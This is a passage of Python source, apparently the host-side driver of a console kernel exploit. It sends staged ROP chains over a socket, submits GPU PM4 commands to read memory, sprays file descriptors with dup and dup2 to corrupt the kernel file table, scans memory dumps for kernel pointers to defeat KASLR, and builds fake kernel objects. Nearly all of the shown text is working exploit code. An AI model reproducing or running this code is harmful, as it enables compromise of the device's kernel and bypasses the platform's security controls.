        print('    gpu-init validation failed')
        return
    stage_b = arena + STAGE_B_OFF

    # 2. Setup fds + receive PAT/IOV.
    setup = build_smoke_setup_stage(N, LC, LK, stage_a, stage_b,
                                    conn_fd_loc, arena)
    pat = make_pat()
    iov = make_iov(arena + PAT_OFF)
    print(f'    smoke: sending setup stage ({len(setup)}B) + PAT/IOV '
          f'({len(pat) + len(iov)}B)')
    conn.sendall(setup.ljust(STAGE_SIZE, b'\x00') + pat + iov)
    rep = recv_n(0x48, 10)
    sv = recv_n(8, 5)
    if len(rep) != 0x48:
        print(f'    setup report missing ({len(rep)}B): {rep.hex()}')
        return
    vals = struct.unpack('<9Q', rep)
    names = ['dmem0_fd', 'gc_fd', 'shm_fd', 'shm2_fd', 'xfer_fd', 'zero_fd',
             'socketpair_ret', 'recv_pat', 'recv_iov']
    for n, v in zip(names, vals):
        print(f'    {n:18s} = 0x{v:x} ({_s64(v)})')
    if len(sv) == 8:
        sv0, sv1 = struct.unpack('<2i', sv)
        print(f'    socketpair         = sv0={sv0} sv1={sv1}')
    else:
        sv0 = sv1 = -1
        print(f'    socketpair sv missing ({len(sv)}B)')
    fds = {
        'dmem': _s64(vals[0]), 'gc': _s64(vals[1]),
        'shm': _s64(vals[2]), 'shm2': _s64(vals[3]),
        'xfer': _s64(vals[4]), 'zero': _s64(vals[5]),
        'sv0': sv0, 'sv1': sv1,
    }
    if (fds['dmem'] < 0 or fds['gc'] < 0 or fds['shm'] < 0 or
            fds['shm2'] < 0 or fds['xfer'] < 0 or fds['zero'] < 0 or
            sv0 < 0 or sv1 < 0):
        print('    setup failed; stopping before map')
        conn.sendall(build_gpu_halt_stage(N, LC, LK, stage_b).ljust(STAGE_SIZE, b'\x00'))
        return

    # 3. Mappings + writev + zero + mlock.
    mapst = build_smoke_map_stage(N, LC, LK, stage_b, stage_a,
                                  conn_fd_loc, arena, fds)
    print(f'    smoke: sending map stage ({len(mapst)}B)')
    conn.sendall(mapst.ljust(STAGE_SIZE, b'\x00'))
    rep = recv_n(0x80, 15)
    if len(rep) != 0x80:
        print(f'    map report missing ({len(rep)}B): {rep.hex()}')
        return
    mv = struct.unpack('<16Q', rep)
    mnames = ['dmem_ptr', 'trunc_shm', 'writev', 'trunc_xfer', 'write_xfer',
              'seek_xfer', 'trunc_shm2', 'mmP', 'mmDST', 'mmCMD', 'mmSRC',
              'zeroDST', 'zeroCMD', 'zeroSRC', 'zeroCOPY', 'mlockP']
    for n, v in zip(mnames, mv):
        print(f'    {n:12s} = 0x{v:x} ({_s64(v)})')
    dmem_ptr = mv[0]
    ok_map = (mv[7] == P756_P and mv[8] == P756_DST and
              mv[9] == P756_CMD and mv[10] == P756_SRC and
              mv[2] == P756_VPLEN and mv[15] == 0)
    if not ok_map:
        print('    map stage sanity failed; stopping before submit')
        conn.sendall(build_gpu_halt_stage(N, LC, LK, stage_a).ljust(STAGE_SIZE, b'\x00'))
        return

    # 4. PM4 GPU read submit + readback.
    submit = build_smoke_submit_stage(N, LC, LK, stage_a, stage_b,
                                      conn_fd_loc, arena, fds['gc'],
                                      dmem_ptr=dmem_ptr)
    pm4 = make_pm4_read(P756_P, P756_DST)
    print(f'    smoke: sending submit stage ({len(submit)}B) + PM4 ({len(pm4)}B)')
    conn.sendall(submit.ljust(STAGE_SIZE, b'\x00') + pm4)
    step_vals = []
    for nm in ('recv_pm4', 'ioctl_submit', 'sleep50'):
        b8 = recv_n(8, 12)
        if len(b8) != 8:
            print(f'    submit step {nm} missing ({len(b8)}B): {b8.hex()}')
            return
        v = struct.unpack('<Q', b8)[0]
        step_vals.append(v)
        print(f'    {nm:14s} = 0x{v:x} ({_s64(v)})')
    blobs = [recv_n(0x40, 5), recv_n(0x40, 5)]
    if dmem_ptr not in (None, 0xFFFFFFFFFFFFFFFF) and dmem_ptr > 0x1000:
        blobs.append(recv_n(0x10, 5))
    svals = step_vals
    print(f'    DST first 0x40 = {blobs[0].hex()}')
    print(f'    DST last  0x40 = {blobs[1].hex()}')
    pat_ok = (blobs[0] == b'\x41' * 0x40 and blobs[1] == b'\x41' * 0x40)
    print(f'    GPU PM4 readback PAT={"OK" if pat_ok else "MISMATCH"}')
    if dmem_ptr not in (None, 0xFFFFFFFFFFFFFFFF) and dmem_ptr > 0x1000:
        print(f'    dmem0 first 0x10 = {blobs[2].hex()}')

    # 5. Load libkernel_web via LoadStartModule, then dlsym on its handle.
    lm = build_smoke_loadmod_stage(N, LC, LK, stage_b, stage_a, conn_fd_loc)
    print(f'    smoke: sending loadmod stage ({len(lm)}B)')
    conn.sendall(lm.ljust(STAGE_SIZE, b'\x00'))
    b8 = recv_n(8, 10)
    if len(b8) != 8:
        print(f'    loadmod report missing ({len(b8)}B): {b8.hex()}')
        return
    mod_handle = struct.unpack('<Q', b8)[0]
    print(f'    LoadStartModule(libkernel_web) = 0x{mod_handle:x} '
          f'({_s64(mod_handle)})')

    if _s64(mod_handle) <= 0:
        print('    loadmod failed; skipping dlsym')
        conn.sendall(build_gpu_halt_stage(N, LC, LK, stage_a).ljust(STAGE_SIZE, b'\x00'))
        return

    dls = build_smoke_dlsym_stage(N, LC, LK, stage_a, stage_b,
                                  conn_fd_loc, arena, mod_handle)
    print(f'    smoke: sending dlsym stage ({len(dls)}B)')
    conn.sendall(dls.ljust(STAGE_SIZE, b'\x00'))
    labels = ['sceKernelDlsym', 'getpid', 'malloc', 'strerror',
              '__error', 'SendNotification', 'open', 'close', 'memcpy']
    for i, lab in enumerate(labels):
        b16 = recv_n(16, 10)
        if len(b16) != 16:
            print(f'    dlsym {lab} report missing ({len(b16)}B): {b16.hex()}')
            break
        rv, ov = struct.unpack('<2Q', b16)
        print(f'    dlsym(h,{lab:17s}) ret=0x{rv:x} ({_s64(rv)}) '
              f'out=0x{ov:x}')
    else:
        # 6. Park the ROP thread only after all dlsym calls complete.
        conn.sendall(build_gpu_halt_stage(N, LC, LK, stage_b).ljust(STAGE_SIZE, b'\x00'))
        print('    smoke complete; ROP thread parked')


# ═══════════════════════════════════════════════════════════════════
# Full probe757 port — host-driven Python implementation
# ═══════════════════════════════════════════════════════════════════
# Arena layout (offsets from malloc'd arena base)
F_PAT = 0x2000
F_IOV = 0x6000
F_SRCBUF = 0xA000
F_SPAGE = 0xE000
F_MSG = 0x10000
F_REPLY = 0x10200
F_STAT = 0x10600
F_OPT = 0x10E00
F_TS = 0x10E10
F_SLEEP50 = 0x10E20
F_SV = 0x10E40
F_IBREAD = 0x10E50
F_SUBREAD = 0x10E60
F_IBWRITE = 0x10E70
F_SUBWRITE = 0x10E80
F_OUT = 0x11000
F_DROUT = 0x11100
F_LIMIT = 0x12000

# probe757 fake page offsets
FAKE_OFF = 0x100
FAKE_OFF2 = 0x200
FAKE_OFF3 = 0x300
FAKE_OFF4 = 0x400
FAKE_OFF5 = 0x500
FAKE_OFF6 = 0x600
FAKE_OFF7 = 0x700
FAKE_OFF8 = 0x800
FAKE_OFF9 = 0xA00
FAKE_OFF10 = 0xB00
WRITE32_OFF = 0x900
FAKE_OFF11 = 0xC00
FAKE_OFF12 = 0xD00
FAKE_OFF13 = 0xE00
FAKE_OFF14 = 0xF00
FAKE_OFF15 = 0x1000
FAKE_OFF16 = 0x1100
FAKE_OPS = 0x1200
FAKE_OFF17 = 0x1300
FAKE_OFF18 = 0x1400
FAKE_OFF19 = 0x1500
FAKE_OFF20 = 0x1600
FAKE_OFF21 = 0x1700
FAKE_OFF22 = 0x1800
SCRATCH_OFF = 0x1F00
WRITE_OFF = 0x80
FAKE_FLAGS = 0x1234567B
FAKE_REFCOUNT = 0x10
RUNLEN = 44
FAKE_OFF_SLOTS = [
    FAKE_OFF, FAKE_OFF2, FAKE_OFF3, FAKE_OFF4, FAKE_OFF5, FAKE_OFF6,
    FAKE_OFF7, FAKE_OFF8, FAKE_OFF9, FAKE_OFF10, FAKE_OFF11, FAKE_OFF12,
    FAKE_OFF13, FAKE_OFF14, FAKE_OFF15, FAKE_OFF16, FAKE_OFF17, FAKE_OFF18,
    FAKE_OFF19, FAKE_OFF20, FAKE_OFF21, FAKE_OFF22,
]
EXT_OFFS = [0x1900, 0x1A00, 0x1B00, 0x1C00, 0x1D00, 0x1E00,
            0x2000, 0x2100, 0x2200, 0x2300, 0x2400, 0x2500,
            0x2600, 0x2700, 0x2800, 0x2900, 0x2A00, 0x2B00,
            0x2C00, 0x2D00, 0x2E00, 0x2F00]
P756_SHMOPS = 0xFFFFFFFF8277FC98
P756_SIG = {
    'STACK_CHK': 0xFFFFFFFF83B5C310,
    'RET1': 0xFFFFFFFF80D08650,
    'RET2': 0xFFFFFFFF809E3DB7,
    'LOCKCLS': 0xFFFFFFFF8277D910,
}
P756_TOTAL_DUPS = 8220
P756_PRE_TOTAL = 4000
P756_DUP_R37 = 588
P756_R9_D9B = 578
P756_R10_DUP = 700
P756_GROW_ROUNDS = 13
P756_MAX_TARGETS = 300
P756_MAX_CAND_FDS = 240

M64 = 0xFFFFFFFFFFFFFFFF

def u32(b, o): return struct.unpack_from('<I', b, o)[0]
def u64(b, o): return struct.unpack_from('<Q', b, o)[0]
def put_u32(b, o, v): struct.pack_into('<I', b, o, v & 0xFFFFFFFF)
def put_u64(b, o, v): struct.pack_into('<Q', b, o, v & M64)
def s64(v): return v if v < (1 << 63) else v - (1 << 64)

def fgetfl_expected(flags):
    f = flags & 0xFFFFFFFF
    return (((f - 1) & 0xFFFFFFFF) + ((f >> 18) & 1)) & 0xFFFFFFFF


LIFE_VIVO = 'VIVO'
LIFE_SORDA = 'CONSOLA SORDA'
LIFE_MUERTO = 'PROCESO MUERTO (kernel vivo)'


def growth_levels():
    """ZCode 29-dic: interim 2048-only rule (default).
    MOTO_LEVELS=2048,4096,8192 re-enables the escalation ladder."""
    import os as _os
    _lvs = {2048: 6, 4096: 12, 8192: 24, 16384: 48}
    _spec = (_os.environ.get('MOTO_LEVELS') or '2048').strip()
    levels = []
    for _x in _spec.split(','):
        _x = _x.strip()
        if _x.isdigit() and int(_x) in _lvs:
            levels.append((int(_x), _lvs[int(_x)]))
    return levels or [(2048, 6)]


def classify_socket_life(nbytes, elapsed, timeout, tol=0.35):
    """Socket life oracle (replaces ICMP ping).

    report != 0          -> VIVO
    0x0 en ~timeout      -> CONSOLA SORDA (no FIN: peer did not answer)
    0x0 antes de timeout -> PROCESO MUERTO (kernel vivo) (FIN del peer)
    """
    if nbytes > 0:
        return LIFE_VIVO
    if elapsed >= timeout - tol:
        return LIFE_SORDA
    return LIFE_MUERTO


# R11bq: run_growth_full catches transport exceptions internally; expose the
# verdict here so exploit.py can override life_state after the call returns.
LAST_TRANSPORT_VERDICT = None
# Result of the last run_growth_full: True if post_ok && verifyOk && jxOk.
LAST_GROW_OK = None


def classify_send_exception(exc):
    """R11bp: life verdict when sendall/recv raises (no recv_n return).

    ConnectionAborted/Reset/BrokenPipe or WSA 10053/10054 -> PROCESO MUERTO
    (peer closed); timeout -> CONSOLA SORDA.  Unknown -> None (keep old).
    """
    name = type(exc).__name__
    if name in ('ConnectionAbortedError', 'ConnectionResetError',
                'BrokenPipeError'):
        return LIFE_MUERTO
    if name in ('timeout', 'TimeoutError'):
        return LIFE_SORDA
    wn = getattr(exc, 'winerror', None)
    en = getattr(exc, 'errno', None)
    if wn in (10053, 10054, 10058, 10061) or en in (32, 54, 104, 88):
        return LIFE_MUERTO
    if wn in (10060,) or en in (110,):
        return LIFE_SORDA
    return None


def p756_find_slide(buf, length):
    known = [P756_SIG['STACK_CHK'], P756_SIG['RET1'], P756_SIG['RET2'],
             P756_SIG['LOCKCLS']]
    counts = {}
    samples = []
    n = min(length, 0x400)
    for off in range(0, n - 7, 8):
        x = u64(buf, off)
        if 0xFFFFFFFF80000000 <= x < 0xFFFFFFFFFFFFFFFF:
            if len(samples) < 12:
                samples.append(f'0x{off:x}=0x{x:x}')
            for u in known:
                if x > u:
                    d = x - u
                    if 0 < d < 0x80000000:
                        counts[d] = counts.get(d, 0) + 1
    best = 0; bestc = 0
    for k, v in counts.items():
        if v > bestc:
            bestc = v; best = k
    return {'slide': best, 'count': bestc, 'samples': samples}


def p756_scan(b, pages=P756_PAGES, size=P756_SZ):
    """Vectorized donor scan (numpy); identical results to the legacy loop."""
    import numpy as np
    res = {'pat': 0, 'zero': 0, 'kptr': 0, 'other': 0, 'pages': '',
           'cap4k': [], 'cap8k': [], 'cap16k': [], 'cap32k': [],
           'cap64k': [], 'tails': [], 'near': [],
           'ptrs': [], 'b': b, 'zcounts': []}
    if pages <= 0 or size < 0x18:
        return res
    nq = size // 8
    need = pages * size
    buf = b if len(b) >= need else bytes(b) + b'\x00' * (need - len(b))
    q = np.frombuffer(buf, dtype=np.uint64, count=pages * nq).reshape(pages, nq)
    is_pat = q == np.uint64(P756_PAT)
    is_zero = q == 0
    is_k = (q >= np.uint64(0x800000000)) & ~is_pat & ~is_zero
    pp = is_pat.sum(axis=1)
    pz = is_zero.sum(axis=1)
    pk = is_k.sum(axis=1)
    po = nq - pp - pz - pk
    res['pat'] = int(pp.sum()); res['zero'] = int(pz.sum())
    res['kptr'] = int(pk.sum()); res['other'] = int(po.sum())
    res['zcounts'] = [int(x) for x in pz.tolist()]
    cap = q[:, 0] & np.uint64(0xFFFFFFFF)
    for val, key in ((0x1000, 'cap4k'), (0x2000, 'cap8k'),
                     (0x4000, 'cap16k'), (0x8000, 'cap32k'),
                     (0x10000, 'cap64k')):
        res[key] = [int(x) for x in
                    np.nonzero(cap == np.uint64(val))[0].tolist()]
    pmask = ((q != 0) & ((q & np.uint64(0x3FFF)) == 0) &
             (q >= np.uint64(0xFFFF800000000000)) &
             (q < np.uint64(0xFFFFFFFF00000000)))
    pi = np.argwhere(pmask)[:20]
    res['ptrs'] = [f'p{int(r)}+0x{int(c) * 8:x}=0x{int(q[r, c]):x}'
                   for r, c in pi]
    t8 = q[:, 1]
    t8_ok = ((t8 != 0) & ((t8 & np.uint64(0x3FFF)) == 0) &
             (t8 >= np.uint64(0xFFFF800000000000)) &
             (t8 < np.uint64(0xFFFFFFFF00000000)))
    kd = ((t8 >= np.uint64(0xFFFFFF8000000000)) &
          (t8 < np.uint64(0xFFFFFFC000000000)))
    sel = t8_ok & kd & (pz >= 2040)
    for pg in np.nonzero(sel)[0].tolist()[:16]:
        pg = int(pg)
        t8v = int(t8[pg]); o0v = int(q[pg, 0]); t16v = int(q[pg, 2])
        pzv = int(pz[pg]); pkv = int(pk[pg]); pov = int(po[pg])
        strong = ((pzv == 2046 and o0v == 0 and pkv == 2 and pov == 0 and
                   (t8v & 0x3FFF) == 0 and
                   0xFFFFFF8000000000 <= t16v < 0xFFFFFFC000000000 and
                   (t16v & 0xFFF) == 8) or
                  (pzv == 2047 and o0v == 0 and pkv == 1 and pov == 0 and
                   (t8v & 0x3FFF) == 0 and t16v == 0))
        res['tails'].append({
            'pg': pg, 'off': 8, 'val': f'{t8v:x}', 'big': t8v,
            'zero': pzv, 'o0': f'{o0v:x}', 'tail16': f'{t16v:x}',
            'strong': strong})
    near_sel = (~sel) & t8_ok & (pz >= 1900)
    for pg in np.nonzero(near_sel)[0].tolist()[:8]:
        pg = int(pg)
        res['near'].append(
            f'p{pg}:0x{int(t8[pg]):x}:z{int(pz[pg])}:o0=0x{int(q[pg, 0]):x}:'
            f't16=0x{int(q[pg, 2]):x}')
    tag = np.full(pages, 4, dtype=np.int8)
    tag[po > 0] = 3
    tag[pk > 0] = 2
    tag[pz == nq] = 1
    tag[pp == nq] = 0
    res['pages'] = ''.join('AZKO.'[t] for t in tag.tolist())
    return res


def p756_scan_targets(scan, region, first_dup, last_dup):
    """Vectorized target scan (numpy); identical tuples to the legacy loop."""
    import numpy as np
    PAY0 = np.uint64(0x20007FFFFFFFFFF)
    PAY1 = np.uint64(0x4000000001FFFFF)
    b = scan['b']
    out = []
    if not b:
        return out
    need = P756_PAGES * P756_SZ
    buf = b if len(b) >= need else bytes(b) + b'\x00' * (need - len(b))
    nq = P756_SZ // 8
    q = np.frombuffer(buf, dtype=np.uint64,
                      count=P756_PAGES * nq).reshape(P756_PAGES, nq)
    m0 = q == PAY0
    m1 = q == PAY1
    row = m0[:, 1:nq - 2] & m1[:, 2:nq - 1]
    k_lim = ((0x2000 - 0x17) - 1) // 8
    head = row[:, :k_lim + 1]
    for pg in np.nonzero(head.any(axis=1))[0].tolist():
        pg = int(pg)
        ph_k = int(np.argmax(head[pg])) % 6
        ks = np.arange(ph_k, 2043, 6)
        ok = row[pg, ks]
        fps = q[pg, ks[ok]]
        good = (fps > np.uint64(0x1000)) & (fps < np.uint64(M64))
        fpg = fps[good].tolist()
        total = len(fpg)
        if total < 30:
            continue
        counts = {}
        for v in fpg:
            counts[v] = counts.get(v, 0) + 1
        bestfp = None; bestcount = 0
        for k, v in counts.items():
            if v > bestcount:
                bestfp = k; bestcount = v
        if bestcount < 30:
            continue
        hit = np.nonzero(fps == np.uint64(bestfp))[0]
        if not len(hit):
            continue
        s = int(ks[ok][int(hit[0])] * 8)
        cands = []
        seen = set()
        for k in range(193):
            num = k * 0x4000 + s - 8
            if num >= 0 and (num % 0x30) == 0:
                fd = num // 0x30
                # R11am: a k=0 (phase-0x8) page has a unique low-fd prefix;
                # s may sit in the dup run, so allow low base fds whose 44-row
                # window reaches firstDup (e.g. s=0xc38 -> fd 65..108).
                if (0 <= fd <= last_dup and
                        fd + RUNLEN - 1 >= first_dup and fd < 65536
                        and fd not in seen):
                    seen.add(fd); cands.append(fd)
        if not cands:
            continue
        out.append({'region': region, 'pg': pg, 's': s, 'fp': int(bestfp),
                    'count': bestcount, 'total': total, 'cands': cands})
    return out



def _run_tag():
    import os
    return (os.environ.get('MOTO_RUN') or time.strftime('%H%M%S')).strip()


def _save_dump(name, data):
    """R11al: guarda dumps en Windows (E:\tmp\opencode) con fallbacks.
    ZCode 29-dic: only when MOTO_SAVEDUMP=1; growth dumps are named
    growth_{level}_{run}.bin so consecutive runs do not overwrite each other."""
    import os
    if os.environ.get('MOTO_SAVEDUMP', '0').strip().lower() not in (
            '1', 'true', 'yes', 'on'):
        return None
    for d in (r'E:\tmp\opencode', '/tmp/opencode', os.path.expanduser('~'),
              '.'):
        try:
            os.makedirs(d, exist_ok=True)
            path = os.path.join(d, name)
            with open(path, 'wb') as fp:
                fp.write(data)
            return path
        except Exception:
            continue
    return None


def p756_grow_diag(scan, chunks):
    """R11al: clasifica paginas donantes + casi-tails (laxo)."""
    b = scan['b']; tags = scan['pages']; z = scan['zcounts']
    hist = {c: tags.count(c) for c in 'AZKO.'}
    kd = lambda v: 0xFFFFFF8000000000 <= v < 0xFFFFFFC000000000
    off8_k = 0; off8_match = 0; match_pz = []; lax = []
    for pg in range(P756_PAGES):
        base = pg * P756_SZ
        q1 = u64(b, base + 8)
        if kd(q1):
            off8_k += 1
            if ((q1 + chunks * 0x4000 + 8) & 0x3FFF) == 8:
                off8_match += 1
                if len(match_pz) < 6:
                    match_pz.append((pg, z[pg]))
        if z[pg] >= 1500:
            for off in range(0, 0x100, 8):
                if kd(u64(b, base + off)):
                    if len(lax) < 8:
                        lax.append((pg, off, z[pg]))
                    break
    top = sorted(range(len(z)), key=lambda p: -z[p])[:3]
    return ('pat=%d zero=%d kptr=%d other=%d A=%d Z=%d K=%d O=%d .=%d '
            'off8_kptr=%d match=%d match(pg,pz)=%s lax=%s topz=%s near=%d' % (
                scan['pat'], scan['zero'], scan['kptr'], scan['other'],
                hist['A'], hist['Z'], hist['K'], hist['O'], hist['.'],
                off8_k, off8_match, match_pz, lax,
                [(p, z[p]) for p in top], len(scan['near'])))


class GpuPort:
    def __init__(self, conn, N, LC, LK, BUF_ADDR, recv_n):
        self.conn = conn; self.N = N; self.LC = LC; self.LK = LK
        self.BUF_ADDR = BUF_ADDR
        self.conn_fd_loc = BUF_ADDR + 0x1000
        self.recv_n = recv_n
        self.arena = 0
        self.stage_a = 0
        self.stage_b = 0
        self.cur_stage = 0
        self.q = {}
        self.page24 = bytearray(P756_SZ)
        self.sPage = bytearray(0x1000)
        self.scan_c1 = None
        self.scan_c2 = None

    def stage_addr(self, which):
        return self.stage_a if which == 'A' else self.stage_b

    def next_which(self, which):
        return 'B' if which == 'A' else 'A'

    def rep_addr(self, stage_addr, off=0):
        return stage_addr + REPORT_OFF + off

    def new_rop(self, stage_addr):
        return Rop(self.N, self.LC, self.LK, stage_addr + 0x50,
                   conn_fd_loc=self.conn_fd_loc)

    def send_and_wait(self, which, builder, payload=b'', report_len=0,
                      timeout=20, extra_timeouts=None):
        stage_addr = self.stage_addr(which)
        next_addr = self.stage_addr(self.next_which(which))
        out = builder(stage_addr, next_addr)
        assert len(out) <= REPORT_OFF, f'stage {which} too large {len(out):#x}'
        self.conn.sendall(out.ljust(STAGE_SIZE, b'\x00') + payload)
        self.cur_stage = self.next_which(which)
        rep = self.recv_n(report_len, timeout) if report_len else b''
        return rep

    # ── small ROP helpers ────────────────────────────────────────────
    def sc(self, r, nr, a1=0, a2=0, a3=0, a4=None, a5=None, out=None):
        _syscall(r, nr, a1, a2, a3, a4=a4, a5=a5, out=out)

    def store(self, r, addr):
        _store_rax(r, addr)

    def recv_into(self, r, dest, length, out=None):
        _recv_into(r, self.conn_fd_loc, dest, length, out=out)

    def write_mem(self, r, addr, length):
        _write_addr(r, self.conn_fd_loc, addr, length)

    def finish(self, r, stage_addr, next_addr, report_len, extra=()):
        _finish_stage(r, stage_addr, next_addr, self.conn_fd_loc,
                      report_len, extra_writes=extra)

    def call_lk(self, r, off, a1, a2=0, a3=0, a4=None, a5=None, out=None):
        """Direct call into libkernel_sys with SysV args (up to a5/r8)."""
        r.align()
        if a5 is not None:
            r.set_r8(a5)
        r.pop_rdi(a1)
        r.pop_rsi(a2)
        r.pop_rdx(a3)
        if a4 is not None:
            r.pop_rcx(a4)
        r.qw(self.LK + off)
        if out is not None:
            self.store(r, out)

    def store_errno(self, r, out_addr):
        # __error() -> pointer; *(pointer) -> errno qword; store low bytes.
        self.call_lk(r, 0x3B20, 0, 0, 0, 0, 0)
        r.qw(self.LK + 0x425C5)   # mov rax, [rax]; ret
        self.store(r, out_addr)

    def clear_r9(self, r):
        # Zero r9 (syscall arg6) using libkernel_sys 0x3af4 zero-reg tail:
        # computes rax=0x3af4, calls it (push ret), zero tail jumps to
        # [rsp-8]=add_rax_rdi, which restores rax and returns through the
        # call gadget's pop rbp; ret.  Clobbers rax/rbx/rcx/rdx/rsi/r8/r9.
        z = self.LK + 0x3AF4
        r.pop_rax(0)
        r.pop_rdi(z)
        r.qw(self.LC + _r.LC_ADD_RAX_RDI)
        r.qw(self.LC + 0x35945)  # call rax; pop rbp; ret
        r.qw(0)                  # dummy rbp

    def emit_dup_raw(self, r, fd, count, out_last=None):
        POP_RAX = self.LC + _r.LC_POP_RAX
        POP_RDI = self.LC + _r.LC_POP_RDI
        STUB = self.LK + SYSCALL_STUBS[41]
        # compact: 5 qwords per dup (matches probe757 p756DupRaw)
        for _ in range(count):
            r.qw(POP_RAX); r.qw(41)
            r.qw(POP_RDI); r.qw(fd)
            r.qw(STUB)
        if out_last is not None:
            self.store(r, out_last)

    def emit_dup2_raw(self, r, oldfd, fds):
        """PASO5: compact dup2(90, oldfd, fd) for each target fd (7 qwords).
        Syscall 90 has no libkernel_sys stub in SYSCALL_STUBS -> clean_syscall
        with rax populated by pop gadget.  Used to re-point live fdtable rows
        in [L/2,L) to a fresh source file object without GPU readback."""
        POP_RAX = self.LC + _r.LC_POP_RAX
        POP_RDI = self.LC + _r.LC_POP_RDI
        POP_RSI = self.LC + _r.LC_POP_RSI
        CLEAN = self.LK + _r.LK['clean_syscall']
        for fd in fds:
            r.qw(POP_RAX); r.qw(90)
            r.qw(POP_RDI); r.qw(oldfd)
            r.qw(POP_RSI); r.qw(fd)
            r.qw(CLEAN)

    def init_session(self):
        init_stage = build_gpu_init_rop(self.N, self.LC, self.LK,
                                        self.BUF_ADDR, self.conn_fd_loc)
        print(f'    gpu: sending init stage ({len(init_stage)}B)')
        self.conn.sendall(init_stage)
        rep = self.recv_n(0x18, 10)
        if len(rep) != 0x18:
            print(f'    gpu-init report missing ({len(rep)}B): {rep.hex()}')
            return False
        magic, arena, stage_a = struct.unpack('<3Q', rep)
        print(f'    gpu-init magic=0x{magic:x} arena=0x{arena:x} stageA=0x{stage_a:x}')
        if magic != MAGIC or not arena or stage_a != arena + STAGE_A_OFF:
            return False
        self.arena = arena
        self.stage_a = stage_a
        self.stage_b = arena + STAGE_B_OFF
        self.cur_stage = 'A'
        self.q = {'arena': arena, 'pid': 0, 'stop': False,
                  'slide': 0, 'slideCount': 0, 'readSafe': False,
                  'firstDup': -1, 'lastDup': -1, 'preEndFd': -1,
                  'gcFd': -1, 'shmFd': -1, 'shm2Fd': -1, 'xferFd': -1,
                  'drainFd': -1, 'drain2Fd': -1, 'sv0': -1, 'sv1': -1,
                  'zeroFd': -1, 'rtmFd': -1, 'd9aCount': 82,
                  'tailChunksByBig': {},
                  'expectedDups': P756_TOTAL_DUPS}
        return True

    def make_msg(self):
        m = bytearray(0x200)
        for i in range(0x200): m[i] = 0xAA
        for i in range(0x98): m[i] = 0
        put_u32(m, 0x00, 0x000001f0 & 0xFFFF)  # write16 low
        m[0] = 0xF0; m[1] = 0x01
        m[2] = 5; m[3] = 4
        put_u32(m, 12, 0x41)
        put_u32(m, 20, 0x1234)
        m[0x98] = 0x58; m[0x99] = 2
        put_u32(m, 0x9C, 0x0100007F)
        m[0xF0] = 0xFF; m[0xF1] = 28
        for k in range(14):
            put_u64(m, 0xF8 + k * 8, 0xDEAD00000000 + k)
        return bytes(m)

    def make_structs(self):
        ib_r = bytearray(16); sub_r = bytearray(16)
        ib_w = bytearray(16); sub_w = bytearray(16)
        cmd = P756_CMD
        for ib in (ib_r, ib_w):
            put_u32(ib, 0, 0xC0023F00)
            put_u32(ib, 4, cmd & 0xFFFFFFFF)
            put_u32(ib, 8, (cmd >> 32) & 0xFFFFFFFF)
        put_u32(ib_r, 12, P756_PAGES * 7)
        put_u32(ib_w, 12, 7)
        for sub, ib_addr in ((sub_r, self.arena + F_IBREAD),
                             (sub_w, self.arena + F_IBWRITE)):
            put_u32(sub, 0, 0)
            put_u32(sub, 4, 1)
            put_u64(sub, 8, ib_addr)
        return bytes(ib_r), bytes(sub_r), bytes(ib_w), bytes(sub_w)

    def build_r0(self, stage_addr, next_addr):
        r = self.new_rop(stage_addr)
        rep = self.rep_addr(stage_addr)
        a = self.arena
        # payload loads in fixed order (host appends identical order)
        self.recv_into(r, a + F_MSG, 0x200, out=rep + 0x48)
        self.recv_into(r, a + F_REPLY, 0x400, out=rep + 0x50)
        self.recv_into(r, a + F_OPT, 0x10, out=rep + 0x58)
        self.recv_into(r, a + F_TS, 0x10, out=rep + 0x60)
        self.recv_into(r, a + F_SLEEP50, 0x10, out=rep + 0x68)
        self.recv_into(r, a + F_PAT, 0x4000, out=rep + 0x70)
        self.recv_into(r, a + F_IOV, P756_PAGES * 0x10, out=rep + 0x78)
        self.recv_into(r, a + F_IBREAD, 16, out=rep + 0x80)
        self.recv_into(r, a + F_SUBREAD, 16, out=rep + 0x88)
        self.recv_into(r, a + F_IBWRITE, 16, out=rep + 0x90)
        self.recv_into(r, a + F_SUBWRITE, 16, out=rep + 0x98)

        # open gc (O_RDWR=2), shms, socketpair, zero, rtm socket
        path_slots = []
        def mkpath(slot): path_slots.append(slot)
        _open_placeholder(r, mkpath, 2, rep + 0x00)  # /dev/gc
        self.sc(r, 482, 1, P756_SHMT | P756_SHMBIG, 0x180, out=rep + 0x08)
        self.sc(r, 482, 1, P756_SHMT, 0x180, out=rep + 0x10)
        self.sc(r, 482, 1, P756_SHMT | P756_SHMBIG, 0x180, out=rep + 0x18)
        self.sc(r, 135, 1, 1, 0, a4=a + F_SV, out=rep + 0x20)
        _open_placeholder(r, mkpath, 0, rep + 0x28)  # /dev/zero
        self.sc(r, 97, 17, 3, 0, out=rep + 0x30)     # AF_ROUTE raw
        self.sc(r, 20, out=rep + 0x38)                # getpid
        self.finish(r, stage_addr, next_addr, 0xA0, extra=[(a + F_SV, 8)])
        paths = [b'/dev/gc\x00', b'/dev/zero\x00']
        for slot, p in zip(path_slots, paths):
            off = r.place(p); r.set(slot, r.addr(off))
        return wrap(r.build(), stage_addr)

    # ── R11z: R1 partido en sub-stages con report por bloque ─────────
    def run_r1_split(self):
        """R1 (R11ai: 1 stage comprimido, submit UNICO del IB completo).
        Un stage con payload PM4 (0x3f00) adjunto: rtm(5)+shm(6) ->
        tcp_send(0x58) -> 4 mmaps MAP_FIXED -> 4x tcp_send(8) -> zero-reads(4)
        +mlock+dupFirst+150 dups -> tcp_send(0x38) -> recv_pm4 -> tcp_send(8)
        -> submit UNICO ioctl(54, GC_SUBMIT, arena+F_SUBREAD; IB de R0 con
        count=576*7=4032 dw) -> tcp_send(8) submit rv -> nanosleep 50 ms ->
        tcp_send(8) sleep rv -> readback DST[0,3,575] -> finish(0x28
        [submit,sleep,dst0,dst3,dst575], extra reply 0x400).
        Sin ladder de counts parciales (R11ai: N=4 muere asincrono).
        Deja q[] como el R1 original (firstDup/lastDup/rtmRecv/slide...)."""
        a = self.arena
        q = self.q

        def build_r1(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            # bloque 1: rtm (5) + shm/ftruncate/writev/xfer (6) -> rep 0x00..0x58
            self.sc(r, 105, q['rtmFd'], 0xFFFF, 0x20, a4=a + F_OPT, a5=16,
                    out=rep + 0x00)
            self.sc(r, 4, q['rtmFd'], a + F_MSG, 0x1F0, out=rep + 0x08)
            self.sc(r, 240, a + F_TS, 0, out=rep + 0x10)
